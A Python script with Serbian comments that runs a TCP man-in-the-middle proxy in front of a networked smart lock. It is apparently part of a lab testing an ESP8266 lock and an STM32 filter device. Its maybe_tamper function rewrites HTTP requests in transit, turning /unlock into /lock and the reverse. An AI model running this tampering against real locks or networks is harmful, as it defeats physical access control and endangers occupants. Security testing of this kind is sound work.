import socket
import threading
import re

# --- PODEŠAVANJA PROXY-JA ---
# LISTEN_HOST = "0.0.0.0"      # Sluša na svim interfejsima na tvom računaru
# LISTEN_PORT = 8080           # Proxy sada sluša na 8080 da izbegnemo blokade Windowsa
# TARGET_IP   = "192.168.50.102" # Prava IP adresa ESP8266 brave
# TARGET_PORT = 80             # Port na bravi ostaje 80


LISTEN_HOST = "0.0.0.0"      
LISTEN_PORT = 8080           
TARGET_IP   = "192.168.60.50" # <-- UMESTO BRAVE, META JE SADA STM32 FILTER!
TARGET_PORT = 80

TAMPER_MODE = True           # True = menja /unlock u /lock i obratno

def maybe_tamper(payload: bytes) -> bytes:
    if not TAMPER_MODE:
        return payload
    
    # Detektujemo i menjamo HTTP zahteve u letu
    if b"GET /unlock" in payload or b"POST /unlock" in payload:
        print("    [TAMPER] Uhvaćen /unlock! Menjam u /lock...")
        return payload.replace(b"/unlock", b"/lock")
    elif b"GET /lock" in payload or b"POST /lock" in payload:
        print("    [TAMPER] Uhvaćen /lock! Menjam u /unlock...")
        return payload.replace(b"/lock", b"/unlock")
        
    return payload

def handle_client(client_socket):
    try:
        # Povezujemo se sa pravom bravom
        target_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        target_socket.connect((TARGET_IP, TARGET_PORT))
    except Exception as e:
        print(f"[-] Greška pri povezivanju sa pravom bravom ({TARGET_IP}): {e}")
        client_socket.close()
        return

    # Startujemo dve niti: jedna za smer klijent -> brava, druga obrnuto
    threading.Thread(target=forward_traffic, args=(client_socket, target_socket, True), daemon=True).start()
    threading.Thread(target=forward_traffic, args=(target_socket, client_socket, False), daemon=True).start()

def forward_traffic(source, destination, is_client_to_target):
    try:
        while True:
            data = source.recv(4096)
            if not data:
                break
            
            # Ako podaci idu od klijenta ka bravi, primenjujemo tamperovanje
            if is_client_to_target:
                modified_data = maybe_tamper(data)
            else:
                modified_data = data
                
            destination.sendall(modified_data)
    except Exception:
        pass
    finally:
        try:
            source.close()
            destination.close()
        except:
            pass

def main():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind((LISTEN_HOST, LISTEN_PORT))
    except PermissionError:
        print(f"[-] Greška: Za slušanje na portu {LISTEN_PORT} su potrebne administratorske privilegije.")
        return

    server.listen(5)
    
    # [FIX] Timeout od 1 sekunde rešava problem sa blokiranjem Ctrl+C na Windowsu!
    server.settimeout(1.0) 

    print(f"[*] TCP MitM Proxy pokrenut na portu {LISTEN_PORT}...")
    print(f"[*] Sav saobraćaj se preusmerava ka pravoj bravi: {TARGET_IP}:{TARGET_PORT}")
    print("[*] Čekam zahteve... (Pritisni Ctrl+C za izlaz)\n")

    try:
        while True:
            try:
                client_sock, addr = server.accept()
                print(f"[+] Pristigla konekcija od klijenta: {addr[0]}:{addr[1]}")
                client_handler = threading.Thread(target=handle_client, args=(client_sock,), daemon=True)
                client_handler.start()
            except socket.timeout:
                # Timeout se dešava svake sekunde, dozvoljavajući Pythonu da proveri Ctrl+C
                continue
    except KeyboardInterrupt:
        print("\n[*] Gasim proxy...")
    finally:
        server.close()

if __name__ == "__main__":
    main()